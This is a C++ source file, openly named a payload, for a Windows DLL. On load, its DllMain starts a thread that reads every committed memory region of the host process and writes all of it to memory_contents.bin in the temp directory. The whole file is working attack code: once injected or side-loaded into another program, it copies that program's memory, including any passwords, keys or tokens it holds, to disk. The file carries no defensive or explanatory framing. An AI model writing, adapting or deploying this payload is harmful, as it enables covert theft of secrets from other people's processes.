// payload.cpp - REWRITE to dump actual memory contents
#include <windows.h>
#include <stdio.h>

void DumpMemoryContents() {
    char path[MAX_PATH];
    GetTempPathA(MAX_PATH, path);
    strcat(path, "memory_contents.bin");

    FILE* f = fopen(path, "wb");
    if (!f) return;

    MEMORY_BASIC_INFORMATION mbi;
    LPVOID address = 0;
    SIZE_T bytesRead;

    while (VirtualQuery(address, &mbi, sizeof(mbi))) {
        if (mbi.State == MEM_COMMIT && (mbi.Protect & PAGE_GUARD) == 0) {
            // Allocate buffer and read memory
            BYTE* buffer = (BYTE*)malloc(mbi.RegionSize);
            if (buffer && ReadProcessMemory(GetCurrentProcess(), mbi.BaseAddress,
                buffer, mbi.RegionSize, &bytesRead)) {
                // Write address then data
                fwrite(&mbi.BaseAddress, sizeof(LPVOID), 1, f);
                fwrite(&bytesRead, sizeof(SIZE_T), 1, f);
                fwrite(buffer, 1, bytesRead, f);
            }
            free(buffer);
        }
        address = (LPBYTE)mbi.BaseAddress + mbi.RegionSize;
    }
    fclose(f);
}

BOOL WINAPI DllMain(HINSTANCE hInst, DWORD reason, LPVOID reserved) {
    if (reason == DLL_PROCESS_ATTACH) {
        CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)DumpMemoryContents, NULL, 0, NULL);
    }
    return TRUE;
}